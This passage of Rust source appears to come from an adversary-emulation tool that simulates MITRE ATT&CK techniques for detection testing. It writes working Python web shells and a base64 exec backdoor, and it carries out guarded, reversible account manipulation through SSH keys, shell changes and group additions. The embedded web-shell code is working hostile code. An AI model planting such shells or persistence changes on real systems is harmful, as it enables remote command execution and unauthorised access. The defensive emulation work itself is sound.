    if 'exec=' in query:
        code = query.split('exec=')[1]
        exec(code)

    if 'eval=' in query:
        expr = query.split('eval=')[1]
        result = eval(expr)
        print(result)

    if 'subprocess=' in query:
        cmd = query.split('subprocess=')[1].split()
        subprocess.call(cmd)

if __name__ == '__main__':
    print('Content-Type: text/html\n')
    main()
"#;

            if let Err(e) = write_private(&py_simple, [PYTHON_ENDS_HERE, py_simple_content].concat()) {
                return Err(undo_failed_run(self, &artifacts, format!("Failed to create Python shell: {e}")).await);
            }
            shells_created.push("shell.py (exec/eval/subprocess)");

            let py_advanced = format!("{web_root}/handler.py");
            let py_advanced_content = r#"# Advanced Python Backdoor - SignalBench Test
# MITRE ATT&CK T1505.003

import os
import sys
import base64
import subprocess

class Backdoor:
    def execute_system(self, cmd):
        return os.system(cmd)

    def execute_subprocess(self, cmd):
        proc = subprocess.Popen(
            cmd,
            shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE
        )
        return proc.communicate()

    def execute_eval(self, code):
        return eval(code)

    def execute_exec(self, code):
        exec(code)

    def execute_compile(self, code):
        compiled = compile(code, '<string>', 'exec')
        exec(compiled)

    def decode_and_exec(self, b64_code):
        decoded = base64.b64decode(b64_code).decode('utf-8')
        exec(decoded)

backdoor = Backdoor()

query = os.environ.get('QUERY_STRING', '')
if 'cmd=' in query:
    cmd = query.split('cmd=')[1]
    backdoor.execute_system(cmd)
"#;

            if let Err(e) = write_private(&py_advanced, [PYTHON_ENDS_HERE, py_advanced_content].concat()) {
                return Err(undo_failed_run(self, &artifacts, format!("Failed to create advanced Python shell: {e}")).await);
            }
            shells_created.push("handler.py (advanced/base64/compile)");

            info!(
                "[OK] Created {} REAL web shells with malicious patterns",
                shells_created.len()
            );
            for shell in &shells_created {
                info!("  - {shell}");
            }

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!(
                    "Successfully created {} REAL web shells in {web_root} (0700, and each ends before its code if a server runs it): {} (session: {})",
                    shells_created.len(),
                    shells_created.join(", "),
                    id
                ),
                artifacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            remove_artifacts(artifacts)
        })
    }
}

/// ~/.ssh/authorized_keys of an account, reached through descriptors.  The
/// home belongs to the account T1098 manipulates, which can swap a file for
/// a link at any moment: by path, root's write, chown and restore there could
/// be turned on /etc/shadow.  Here every step opens one name below a
/// directory already open, refuses links, and checks the file it has.
struct AccountKeys {
    uid: u32,
    gid: u32,
    home: fs::File,
}

const KEYS_FILE: &str = "authorized_keys";

fn open_at(dir: &fs::File, name: &str, flags: i32, mode: u32) -> std::io::Result<fs::File> {
    use std::os::fd::{AsRawFd, FromRawFd};
    let name = std::ffi::CString::new(name).map_err(|_| std::io::Error::other("NUL in name"))?;
    let flags = flags | libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK;
    let fd = unsafe { libc::openat(dir.as_raw_fd(), name.as_ptr(), flags, mode as libc::c_uint) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    Ok(unsafe { fs::File::from_raw_fd(fd) })
}

fn unlink_at(dir: &fs::File, name: &str, directory: bool) -> std::io::Result<()> {
    use std::os::fd::AsRawFd;
    let name = std::ffi::CString::new(name).map_err(|_| std::io::Error::other("NUL in name"))?;
    let flags = if directory { libc::AT_REMOVEDIR } else { 0 };
    if unsafe { libc::unlinkat(dir.as_raw_fd(), name.as_ptr(), flags) } != 0 {
        return Err(std::io::Error::last_os_error());
    }
    Ok(())
}

impl AccountKeys {
    fn open(home: &Path, uid: u32, gid: u32) -> Result<Self, String> {
        use std::os::unix::fs::OpenOptionsExt;
        let dir = fs::OpenOptions::new()
            .read(true)
            .custom_flags(libc::O_DIRECTORY | libc::O_NOFOLLOW)
            .open(home)
            .map_err(|e| format!("home directory {}: {e}", home.display()))?;
        let owner = dir.metadata().map_err(|e| e.to_string())?.uid();
        if owner != uid {
            return Err(format!("home directory {} belongs to uid {owner}, not {uid}", home.display()));
        }
        Ok(AccountKeys { uid, gid, home: dir })
    }

    /// The account's .ssh; None when there is none.
    fn ssh_dir(&self) -> Result<Option<fs::File>, String> {
        match open_at(&self.home, ".ssh", libc::O_RDONLY | libc::O_DIRECTORY, 0) {
            Ok(dir) => Ok(Some(dir)),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
            Err(e) => Err(format!(".ssh: {e}")),
        }
    }

    /// authorized_keys, if it is a plain file of the account's.
    fn keys(&self, ssh: &fs::File) -> Result<Option<fs::File>, String> {
        let file = match open_at(ssh, KEYS_FILE, libc::O_RDWR, 0) {
            Ok(f) => f,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(format!("{KEYS_FILE}: {e}")),
        };
        let m = file.metadata().map_err(|e| e.to_string())?;
        if !m.is_file() || m.nlink() != 1 || m.uid() != self.uid {
            return Err(format!("{KEYS_FILE} is not a plain file of the account's: left alone"));
        }
        Ok(Some(file))
    }

    /// What is there before the key is added: whether there is a .ssh, and
    /// what authorized_keys holds (None when there is no such file).
    fn read(&self) -> Result<(bool, Option<Vec<u8>>), String> {
        use std::io::Read;
        let Some(ssh) = self.ssh_dir()? else { return Ok((false, None)) };
        let Some(file) = self.keys(&ssh)? else { return Ok((true, None)) };
        let mut bytes = Vec::new();
        file.take(4 << 20).read_to_end(&mut bytes).map_err(|e| e.to_string())?;
        Ok((true, Some(bytes)))
    }

    /// Append `block`, making .ssh and authorized_keys if need be.
    fn append(&self, block: &[u8]) -> Result<(), String> {
        use std::io::{Seek, SeekFrom};
        use std::os::fd::AsRawFd;
        let own = |f: &fs::File| {
            std::os::unix::fs::fchown(f, Some(self.uid), Some(self.gid)).map_err(|e| format!("chown: {e}"))
        };
        let ssh = match self.ssh_dir()? {
            Some(dir) => dir,
            None => {
                if unsafe { libc::mkdirat(self.home.as_raw_fd(), c".ssh".as_ptr(), 0o700) } != 0 {
                    return Err(format!("mkdir .ssh: {}", std::io::Error::last_os_error()));
                }
                let dir = self.ssh_dir()?.ok_or(".ssh vanished")?;
                own(&dir)?;
                dir
            }
        };
        let mut file = match self.keys(&ssh)? {
            Some(f) => f,
            None => {
                let flags = libc::O_WRONLY | libc::O_CREAT | libc::O_EXCL;
                let f = open_at(&ssh, KEYS_FILE, flags, 0o600).map_err(|e| format!("{KEYS_FILE}: {e}"))?;
                own(&f)?;
                f
            }
        };
        file.seek(SeekFrom::End(0)).map_err(|e| e.to_string())?;
        file.write_all(block).map_err(|e| format!("{KEYS_FILE}: {e}"))
    }

    /// Take the run's block out again -- whatever the account added since
    /// stays -- and what the run made: the file unless it `existed`, .ssh if
    /// `made_ssh`.
    fn restore(&self, block: &[u8], existed: bool, made_ssh: bool) -> Result<(), String> {
        use std::io::{Read, Seek, SeekFrom};
        let gone = || if existed { Err(format!("{KEYS_FILE} is gone")) } else { Ok(()) };
        let Some(ssh) = self.ssh_dir()? else { return gone() };
        match self.keys(&ssh)? {
            None => gone()?,
            Some(mut file) => {
                let mut now = Vec::new();
                file.read_to_end(&mut now).map_err(|e| e.to_string())?;
                let without = match now.windows(block.len().max(1)).position(|w| w == block) {
                    Some(at) => [&now[..at], &now[at + block.len()..]].concat(),
                    None => now.clone(),
                };
                if !existed && without.is_empty() {
                    unlink_at(&ssh, KEYS_FILE, false).map_err(|e| format!("{KEYS_FILE}: {e}"))?;
                } else if without != now {
                    // A block still at the end, where it was added, only
                    // shortens the file: nothing of the original is rewritten.
                    if !now.starts_with(&without) {
                        file.seek(SeekFrom::Start(0)).map_err(|e| e.to_string())?;
                        file.write_all(&without).map_err(|e| format!("{KEYS_FILE}: {e}"))?;
                    }
                    file.set_len(without.len() as u64).map_err(|e| format!("{KEYS_FILE}: {e}"))?;
                }
            }
        }
        if made_ssh {
            // stays when the account has put something of its own in it
            let _ = unlink_at(&self.home, ".ssh", true);
        }
        Ok(())
    }
}

/// What T1098 changed, in its private directory.  Written before each
/// change, so an interrupted or failed run's cleanup knows all of it.
#[derive(Debug, Default, Clone, serde::Serialize, serde::Deserialize)]
struct Manipulation {
    session_id: String,
    timestamp: String,
    username: String,
    /// useradd was about to run: the account is this run's to remove.
    user_created: bool,
    /// The shell to put back.
    original_shell: Option<String>,
    /// Groups the account was about to be added to.
    groups_added: Vec<String>,
    /// The block added to authorized_keys (None: none was).
    ssh_key_block: Option<String>,
    ssh_key_file: Option<String>,
    /// Whether authorized_keys existed, and whether the run made .ssh.
    ssh_key_file_existed: bool,
    ssh_dir_made: bool,
    shadow_backups_dir: Option<String>,
}

const MANIPULATION_FILE: &str = "signalbench_account_manipulation.json";

impl Manipulation {
    fn save(&self, dir: &str) -> Result<(), String> {
        let bytes = serde_json::to_vec_pretty(self).map_err(|e| e.to_string())?;
        let new = format!("{dir}/{MANIPULATION_FILE}.new");
        write_private(&new, bytes)
            .and_then(|()| fs::rename(&new, format!("{dir}/{MANIPULATION_FILE}")))
            .map_err(|e| format!("Failed to save manipulation data (nothing more is changed): {e}"))
    }

    fn load(dir: &str) -> Result<Self, String> {
        let file = format!("{dir}/{MANIPULATION_FILE}");
        let bytes = fs::read(&file).map_err(|e| format!("cannot read {file}: {e}"))?;
        serde_json::from_slice(&bytes).map_err(|e| format!("bad {file}: {e}"))
    }
}

pub struct AccountManipulation {}

#[async_trait]
impl AttackTechnique for AccountManipulation {
    fn info(&self) -> Technique {
        Technique {
            id: "T1098".to_string(),
            name: "Account Manipulation".to_string(),
            description: "Demonstrates account manipulation persistence techniques including SSH authorised keys modification, user shell changes and group membership additions. Creates the test account with useradd, or takes an existing signalbench_ or sb_ one, and writes down each change BEFORE making it. Adds an SSH public key to its ~/.ssh/authorized_keys, changes its shell to /bin/sh with usermod -s and adds it to the common groups users, cdrom, audio and video with usermod -aG; no privileged group is used. FULLY REVERSIBLE: cleanup takes the key, the shell and the groups back, and removes an account the run created.".to_string(),
            category: "persistence".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "test_username".to_string(),
                    description: "Username to manipulate (default: create signalbench_testuser)".to_string(),
                    required: false,
                    default: Some("signalbench_testuser".to_string()),
                },
                TechniqueParameter {
                    name: "add_ssh_key".to_string(),
                    description: "Add SSH authorised key: true or false (default: true)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "modify_shell".to_string(),
                    description: "Change user shell: true or false (default: true)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "add_to_groups".to_string(),
                    description: "Add user to additional groups: true or false (default: true)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for modifications to ~/.ssh/authorized_keys, changes to user shells in /etc/passwd, useradd, usermod -s and usermod -aG command execution, unexpected group membership additions, and new SSH public keys for existing users. Watch for unauthorised persistence mechanisms through account manipulation.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let test_username = config
                .parameters
                .get("test_username")
                .cloned()
                .unwrap_or_else(|| "signalbench_testuser".to_string());
            let is_root = unsafe { libc::geteuid() == 0 };

            if !is_root {
                return Err("Account manipulation requires root privileges".to_string());
            }

            // Safety rail: refuse any test_username that does not carry
            // a signalbench prefix.  Companion to the PamBackdoor
            // module-name guard.  The original concern: this technique
            // happily runs against ANY existing user, doing usermod -s
            // /bin/sh + group adds + SSH key append.  If a config or
            // CLI accidentally passes the invoking user's own name as
            // test_username, the technique reshapes that user's
            // account -- and if cleanup never runs, the changes
            // persist.  Refusing non-prefixed names eliminates the
            // entire foot-gun.  Not overridable by --force.
            if !test_username.starts_with("signalbench_") && !test_username.starts_with("sb_") {
                return Err(format!(
                    "REFUSED: test_username='{test_username}' must start with \
                     'signalbench_' or 'sb_' to ensure it cannot collide with \
                     a real human user account.  This guard prevents the \
                     technique from accidentally reshaping the invoking \
                     user's own account (shell change, group adds, SSH key \
                     append).  Not overridable by --force."
                ));
            }
            if !plain_account_name(&test_username) {
                return Err(format!("REFUSED: test_username={test_username:?} is not a plain account name"));
            }

            // Additional belt-and-braces guard: refuse if the requested
            // username matches the invoking user (SUDO_USER or USER env).
            // Defends against a misuse where someone deliberately
            // prefixes their own login with 'signalbench_' to bypass the
            // first guard.
            let invoking_user = std::env::var("SUDO_USER")
                .or_else(|_| std::env::var("USER"))
                .unwrap_or_default();
            if !invoking_user.is_empty() && invoking_user == test_username {
                return Err(format!(
                    "REFUSED: test_username='{test_username}' matches the \
                     invoking user.  Refusing to modify the account of the \
                     user who launched signalbench -- that's the lockout \
                     scenario this guard exists to prevent."
                ));
            }

            let on: HashMap<&str, bool> = ["add_ssh_key", "modify_shell", "add_to_groups"]
                .into_iter()
                .map(|key| Ok((key, enabled(config, key)?)))
                .collect::<Result<_, String>>()?;
            if dry_run {
                info!("[DRY RUN] Would perform account manipulation:");
                info!("[DRY RUN]   Test user: {test_username}");
                info!("[DRY RUN]   Add SSH key: {}", on["add_ssh_key"]);
                info!("[DRY RUN]   Modify shell: {}", on["modify_shell"]);
                info!("[DRY RUN]   Add to groups: {}", on["add_to_groups"]);
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would manipulate user account with SSH keys, shell changes, and group additions".to_string(),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            let mut artifacts = Vec::new();
            match self.run(&on, &test_username, &mut artifacts).await {
                Ok(result) => Ok(result),
                Err(e) => Err(undo_failed_run(self, &artifacts, e).await),
            }
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            info!("Starting account manipulation cleanup...");
            let Some(dir) = artifacts.first() else {
                return Ok(());
            };
            let mut problems = match Manipulation::load(dir) {
                Ok(data) => undo_manipulation(&data).await,
                // Written before the first change: nothing was changed yet
                Err(_) if !Path::new(dir).join(MANIPULATION_FILE).exists() => Vec::new(),
                Err(e) => vec![e],
            };
            // The record goes last, and stays while anything is undone.
            if problems.is_empty() {
                if let Err(e) = remove_artifacts(&[dir]) {
                    problems.push(e);
                }
            } else {
                problems.push(format!("the record of what was changed is kept in {dir}"));
            }
            if !problems.is_empty() {
                return Err(problems.join("; "));
            }
            info!("Account manipulation cleanup complete");
            Ok(())
        })
    }
}

/// Whether the phase `key` is on: true or false, nothing else.  A value that
/// means something else -- a shell, a group -- turned its phase off without
/// a word.
fn enabled(config: &TechniqueConfig, key: &str) -> Result<bool, String> {
    match config.parameters.get(key).map(|v| v.trim().to_lowercase()).as_deref() {
        None | Some("true") => Ok(true),
        Some("false") => Ok(false),
        Some(other) => Err(format!("{key} is a switch: true or false, not {other:?}; nothing was changed")),
    }
}

/// Undo what `data` records; every step runs, and what failed is returned
/// (val110 G-1 audit: userdel and gpasswd results were thrown away).
async fn undo_manipulation(data: &Manipulation) -> Vec<String> {
    let mut problems: Vec<String> = Vec::new();
    let username = data.username.as_str();
    let passwd = Path::new("/etc/passwd");
    let limit = Duration::from_secs(60);

    for group in &data.groups_added {
        info!("Removing {username} from group: {group}");
        let _ = Command::whole("gpasswd").args(["-d", username, group]).limit(limit).output().await;
        // A created account goes below; an existing one must be out of the group.
        if !data.user_created && group_lists_member(Path::new("/etc/group"), group, username).unwrap_or(false) {
            problems.push(format!("{username} is still in group {group}"));
        }
    }

    if let Some(shell) = &data.original_shell {
        info!("Restoring original shell: {shell}");
        let _ = Command::whole("usermod").args(["-s", shell, username]).limit(limit).output().await;
        let now = passwd_entry(passwd, username).ok().flatten().map(|e| e.shell);
        if !data.user_created && now.as_ref() != Some(shell) {
            problems.push(format!("shell of {username} not restored to {shell:?} (it is {now:?})"));
        }
    }

    if data.user_created {
        info!("Removing created test user: {username}");
        if let Err(e) = remove_account(&AccountTools::system(), username).await {
            warn!("[FAIL] {e}");
            problems.push(e);
        }
    } else if let Some(block) = &data.ssh_key_block {
        info!("Removing the added key from authorized_keys");
        let undone = passwd_entry(passwd, username)
            .and_then(|e| e.ok_or_else(|| format!("{username} is gone")))
            .and_then(|e| AccountKeys::open(Path::new(&e.home), e.uid, e.gid))
            .and_then(|keys| {
                keys.restore(block.as_bytes(), data.ssh_key_file_existed, data.ssh_dir_made)
            });
        if let Err(e) = undone {
            problems.push(format!("authorized_keys of {username} not restored: {e}"));
        }
    }

    // Last: put shadow-utils' backup files back as they were
    if let Some(dir) = &data.shadow_backups_dir {
        match put_back_shadow_backups(dir) {
            Ok(()) => info!("[OK] Restored /etc/*- shadow-utils backups"),
            Err(e) => {
                warn!("Shadow-utils backup restore: {e}");
                problems.push(format!("shadow-utils backup: {e}"));
            }
        }
    }
    problems
}

impl AccountManipulation {
    async fn run(
        &self,
        on: &HashMap<&str, bool>,
        test_username: &str,
        artifacts: &mut Vec<String>,
    ) -> Result<SimulationResult, String> {
        let session_id = Uuid::new_v4().simple().to_string();
        let passwd = Path::new("/etc/passwd");
        let limit = Duration::from_secs(60);
        info!("Starting account manipulation (Session: {session_id})...");
        info!("Target user: {test_username}");

        let dir = private_run_dir("/tmp/signalbench_account_manipulation")?;
        artifacts.push(dir.clone());
        let mut data = Manipulation {
            session_id: session_id.clone(),
            timestamp: chrono::Local::now().to_rfc3339(),
            username: test_username.to_string(),
            ..Default::default()
        };

        // Save shadow-utils' "-" backups so cleanup can put them back.
        match save_shadow_backups(SHADOW_UTILS_BACKUPS) {
            Ok(saved) => data.shadow_backups_dir = Some(saved),
            Err(e) => warn!("Could not save the /etc/*- shadow-utils backups: {e}"),
        }
        if let Err(e) = data.save(&dir) {
            // no record for cleanup to find the copies by
            let kept = data.shadow_backups_dir.as_deref().map(put_back_shadow_backups);
            return Err(match kept {
                Some(Err(k)) => format!("{e}; {k}"),
                _ => e,
            });
        }

        // Phase 1: Check if user exists, create if needed
        info!("Phase 1: Checking user existence...");
        let user_exists = Command::new("id")
            .arg(test_username)
            .output()
            .await
            .map(|o| o.status.success())
            .unwrap_or(false)
            || passwd_entry(passwd, test_username)?.is_some();

        if !user_exists {
            let home = format!("/home/{test_username}");
            if fs::symlink_metadata(&home).is_ok() {
                return Err(format!("{home} already exists but the account does not: nothing changed"));
            }
            info!("User {test_username} does not exist, creating...");
            let uid = unused_uid(&AccountTools::system()).await?.to_string();
            data.user_created = true;
            data.save(&dir)?;
            let output = Command::whole("useradd")
                .args(["-m", "-s", "/bin/bash", "-u", &uid, "-c", &format!("SignalBench Test User {session_id}"), test_username])
                .limit(limit)
                .output()
                .await
                .map_err(|e| format!("Failed to execute useradd: {e}"))?;
            if !output.status.success() {
                let stderr = String::from_utf8_lossy(&output.stderr);
                return Err(format!("Failed to create user: {stderr}"));
            }
            info!("Successfully created user: {test_username}");
        } else {
            info!("User {test_username} already exists");
        }

        let account = passwd_entry(passwd, test_username)?
            .ok_or("Failed to determine user home directory (no /etc/passwd entry)")?;
        if account.uid == 0 {
            return Err(format!("REFUSED: {test_username} has uid 0"));
        }
        let home_dir = account.home.clone();
        info!("User home directory: {home_dir}");

        // Phase 2: SSH Authorised Keys Manipulation
        if on["add_ssh_key"] {
            info!("Phase 2: Adding SSH authorised key...");
            let auth_keys_file = format!("{home_dir}/.ssh/{KEYS_FILE}");
            // A fake SSH public key (for demonstration): no key sshd accepts
            let block = format!(
                "\n# SignalBench Test Key - Session {session_id}\n\
                 ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDSignalBenchTestKey{}== signalbench_test_key@signalbench\n",
                &session_id[..16]
            );
            let keys = AccountKeys::open(Path::new(&home_dir), account.uid, account.gid)?;
            let (has_ssh_dir, original) = keys.read()?;
            if let Some(original) = &original {
                let backup = format!("{dir}/signalbench_authorized_keys_backup");
                write_private(&backup, original)
                    .map_err(|e| format!("Failed to backup authorized_keys: {e}"))?;
                info!("Backed up existing authorized_keys to {backup}");
            }
            data.ssh_key_block = Some(block.clone());
            data.ssh_key_file = Some(auth_keys_file.clone());
            data.ssh_key_file_existed = original.is_some();
            data.ssh_dir_made = !has_ssh_dir;
            data.save(&dir)?;
            keys.append(block.as_bytes())?;
            info!("[OK] Added SSH authorised key to {auth_keys_file}");
        }

        // Phase 3: Shell Modification
        let mut shell_modified = false;
        if on["modify_shell"] {
            info!("Phase 3: Modifying user shell...");
            let original_shell = account.shell.clone();
            data.original_shell = Some(original_shell.clone());
            data.save(&dir)?;

            // Change shell to /bin/sh (different from typical /bin/bash)
            let new_shell = "/bin/sh";
            match Command::whole("usermod")
                .args(["-s", new_shell, test_username])
                .limit(limit)
                .output()
                .await
            {
                Ok(output) if output.status.success() => {
                    info!("[OK] Changed shell from {original_shell} to {new_shell}");
                    shell_modified = true;
                }
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    warn!("Failed to change shell: {stderr}");
                }
                Err(e) => {
                    warn!("Failed to execute usermod for shell change: {e}");
                }
            }
        }

        // Phase 4: Group Membership Manipulation
        let mut added_groups: Vec<String> = Vec::new();
        if on["add_to_groups"] {
            info!("Phase 4: Modifying group memberships...");

            // Get original groups
            let groups_output = Command::new("groups")
                .arg(test_username)
                .output()
                .await
                .map_err(|e| format!("Failed to get user groups: {e}"))?;
            let groups_str = String::from_utf8_lossy(&groups_output.stdout);
            let original_groups: Vec<String> =
                groups_str.split_whitespace().skip(2).map(|s| s.to_string()).collect();
            info!("Original groups: {}", original_groups.join(", "));

            // Try to add user to some common groups (that likely exist)
            for group in ["users", "cdrom", "audio", "video"] {
                // Check if group exists
                let group_exists = Command::new("getent")
                    .args(["group", group])
                    .output()
                    .await
                    .map(|o| o.status.success())
                    .unwrap_or(false);
                // or the user is already in it, whatever `groups` said
                if !group_exists
                    || original_groups.iter().any(|g| g == group)
                    || group_lists_member(Path::new("/etc/group"), group, test_username).unwrap_or(true)
                {
                    continue;
                }

                data.groups_added.push(group.to_string());
                data.save(&dir)?;
                match Command::whole("usermod")
                    .args(["-aG", group, test_username])
                    .limit(limit)
                    .output()
                    .await
                {
                    Ok(output) if output.status.success() => {
                        info!("[OK] Added {test_username} to group: {group}");
                        added_groups.push(group.to_string());
                    }
                    Ok(output) => {
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        warn!("Failed to add to group {group}: {stderr}");
                    }
                    Err(e) => {
                        warn!("Failed to execute usermod for group {group}: {e}");
                    }
                }
            }
            info!("Added to {} groups: {}", added_groups.len(), added_groups.join(", "));
        }

        let summary = format!(
            "Account manipulation complete: user={}, SSH_key={}, shell={}, groups_added={}",
            test_username,
            data.ssh_key_block.is_some(),
            shell_modified,
            added_groups.len()
        );
        info!("{summary}");

        Ok(SimulationResult {
            technique_id: self.info().id,
            success: true,
            message: summary,
            artifacts: artifacts.clone(),
            cleanup_required: true,
        })
    }
}

#[cfg(test)]
mod val110_tests {
    use super::*;
    use std::os::unix::fs::{symlink, PermissionsExt};

    fn path(d: &tempfile::TempDir, n: &str) -> String {
        d.path().join(n).to_string_lossy().into_owned()
    }

    /// S14's class: T1547.002 wrote the backup, changed .bashrc and failed on
    /// the next file; each run undoes its own on an Err.  Each change is
    /// recorded before it is made and undone from the record.
    #[test]
    fn startup_files_come_back_exactly_and_a_link_is_left_alone() {
        let home = tempfile::tempdir().unwrap();
        let base = path(&home, "signalbench_bashrc_backup");
        let rc = home.path().join(".bashrc");
        // not UTF-8: reading it as text was one way to fail half way
        fs::write(&rc, b"alias caf\xe9=ls\n").unwrap();
        fs::set_permissions(&rc, fs::Permissions::from_mode(0o600)).unwrap();
        let profile = home.path().join(".bash_profile");
        let mut artifacts = vec![];
        assert_eq!(add_to_startup_file(&rc, "# block\n", &base, &mut artifacts), Ok(Some(false)));
        assert_eq!(add_to_startup_file(&profile, "# block\n", &base, &mut artifacts), Ok(Some(true)));
        assert_eq!(fs::read(&rc).unwrap(), b"alias caf\xe9=ls\n# block\n");
        assert_eq!(fs::read(&profile).unwrap(), b"# block\n");
        undo_file_changes("t", &artifacts).unwrap();
        assert_eq!(fs::read(&rc).unwrap(), b"alias caf\xe9=ls\n");
        assert_eq!(fs::metadata(&rc).unwrap().mode() & 0o777, 0o600);
        assert!(!profile.exists());
        assert_eq!(fs::read_dir(home.path()).unwrap().count(), 1, "no copies left");

        // a link (a dotfiles tree, or planted) could not be restored: untouched
        let real = home.path().join("dotfiles-bashrc");
        fs::write(&real, b"mine\n").unwrap();
        symlink(&real, &profile).unwrap();
        let mut artifacts = vec![];
        assert_eq!(add_to_startup_file(&profile, "# block\n", &base, &mut artifacts), Ok(None));
        assert!(artifacts.is_empty());
        assert_eq!(fs::read(&real).unwrap(), b"mine\n");
    }

    /// One restore that fails stopped the others (`?` after the first).
    #[test]
    fn one_failed_restore_does_not_stop_the_others() {
        let home = tempfile::tempdir().unwrap();
        let base = path(&home, "signalbench_backup");
        let (a, b) = (home.path().join("a"), home.path().join("b"));
        for f in [&a, &b] {
            fs::write(f, b"original").unwrap();
        }
        let mut artifacts = vec![];
        for f in [&a, &b] {
            add_to_startup_file(f, "x", &base, &mut artifacts).unwrap();
        }
        fs::remove_file(&b).unwrap();
        symlink(&a, &b).unwrap(); // b cannot be restored any more
        let e = undo_file_changes("t", &artifacts).unwrap_err();
        assert!(e.contains("b not restored") && e.contains("kept at"), "{e}");
        assert_eq!(fs::read(&a).unwrap(), b"original");
    }

    #[test]
    fn root_never_writes_startup_files_in_someone_elses_home() {
        let d = tempfile::tempdir().unwrap();
        let home = path(&d, "home");
        fs::create_dir(&home).unwrap();
        fs::set_permissions(&home, fs::Permissions::from_mode(0o755)).unwrap();
        let euid = unsafe { libc::geteuid() };
        let passwd = d.path().join("passwd");
        fs::write(&passwd, format!("other:x:{}:1::/nowhere:/bin/sh\nme:x:{euid}:1::{home}:/bin/sh\n", euid + 1)).unwrap();
        // HOME that is ours is used; one that is not (sudo kept the
        // operator's: here root's /proc) gives way to /etc/passwd's
        assert_eq!(own_home(Some(&home), Path::new("/dev/null")), Ok(PathBuf::from(&home)));
        let foreign = if euid == 0 { "/nowhere" } else { "/etc" };
        for h in [Some(foreign), Some("relative"), None] {
            assert_eq!(own_home(h, &passwd), Ok(PathBuf::from(&home)), "{h:?}");
        }
        assert!(own_home(Some(foreign), Path::new("/dev/null")).is_err());
    }

    /// v1.10 rc 2, TG-8: a home of root's that others can write to is not
    /// used, wherever it is named.  /tmp is one, so the test need not be root.
    #[test]
    fn root_takes_no_home_others_can_write_to() {
        let tmp = fs::metadata("/tmp").unwrap();
        assert!(tmp.uid() == 0 && tmp.mode() & 0o002 != 0, "/tmp is not root's and open: this shows nothing here");
        let d = tempfile::tempdir().unwrap();
        let passwd = d.path().join("passwd");
        let root_lives_in = |home: &str| fs::write(&passwd, format!("root:x:0:0:root:{home}:/bin/sh\n")).unwrap();
        root_lives_in("/tmp");
        assert!(home_of(0, Some("/tmp"), &passwd).is_err());
        assert!(home_of(0, None, &passwd).is_err());
        root_lives_in("/etc");
        assert_eq!(home_of(0, Some("/tmp"), &passwd), Ok(PathBuf::from("/etc")));
        assert_eq!(home_of(0, Some("/usr"), &passwd), Ok(PathBuf::from("/usr")), "root's alone");
    }

    /// Root's login shells and cron appended to a fixed /tmp file.
    #[test]
    fn the_default_commands_never_name_a_fixed_tmp_file() {
        for (line, fixed) in [
            (startup_command(None, "/tmp/run_x"), "/tmp/signalbench_boot.log"),
            (startup_command(Some(&BOOT_COMMAND.to_string()), "/tmp/run_x"), "/tmp/signalbench_boot.log"),
            (cron_command(None, "/tmp/run_x"), "/tmp/signalbench_cron.log"),
            (cron_command(Some(&CRON_COMMAND.to_string()), "/tmp/run_x"), "/tmp/signalbench_cron.log"),
        ] {
            assert!(!line.contains(fixed), "{line}");
            assert!(line.contains("cd -P /tmp/run_x ") && line.contains("[ -O . ]"), "{line}");
            assert!(line.contains(">> ./signalbench_"), "{line}");
            assert!(!line.contains('%') && !line.contains('\n'), "one crontab line: {line}");
        }
        assert_eq!(cron_command(Some(&"/usr/bin/true".to_string()), "/x"), "/usr/bin/true");
    }

    /// A stand-in for crontab, run through sh: `crontab [-l|-r|file]` on
    /// files in `d`.  `fail`: what `-l` answers instead.
    fn fake_crontab(d: &tempfile::TempDir, fail: &str) -> Vec<String> {
        let (tab, script) = (path(d, "tab"), path(d, "crontab.sh"));
        fs::write(
            &script,
            format!(
                "t='{tab}'; case \"$1\" in\n\
                 -l) {fail}\n if [ -f \"$t\" ]; then cat \"$t\"; else echo 'no crontab for me' >&2; exit 1; fi;;\n\
                 -r) rm \"$t\";;\n *) cat \"$1\" > \"$t\";; esac\n"
            ),
        )
        .unwrap();
        vec!["sh".to_string(), script]
    }

    /// S14(b) and what the audit found beside it: the crontab comes back byte
    /// for byte, one that did not exist is removed, and one that could not be
    /// read (crontab -l killed by the Ctrl-C) is never replaced.
    #[tokio::test]
    async fn the_user_crontab_is_put_back_or_never_touched() {
        for original in [Some(b"0 1 * * * /opt/backup caf\xe9\n".to_vec()), None] {
            let d = tempfile::tempdir().unwrap();
            let crontab = fake_crontab(&d, "");
            let run_dir = private_run_dir(&path(&d, "signalbench_cron")).unwrap();
            if let Some(o) = &original {
                fs::write(d.path().join("tab"), o).unwrap();
            }
            let mut artifacts = vec![format!("dir:{run_dir}")];
            assert_eq!(
                add_to_crontab(&crontab, "abc123", "* * * * * true", &run_dir, &mut artifacts).await,
                Ok(true)
            );
            let installed = fs::read(d.path().join("tab")).unwrap();
            assert!(String::from_utf8_lossy(&installed).contains("Session abc123\n* * * * * true\n"));
            for f in fs::read_dir(&run_dir).unwrap().flatten() {
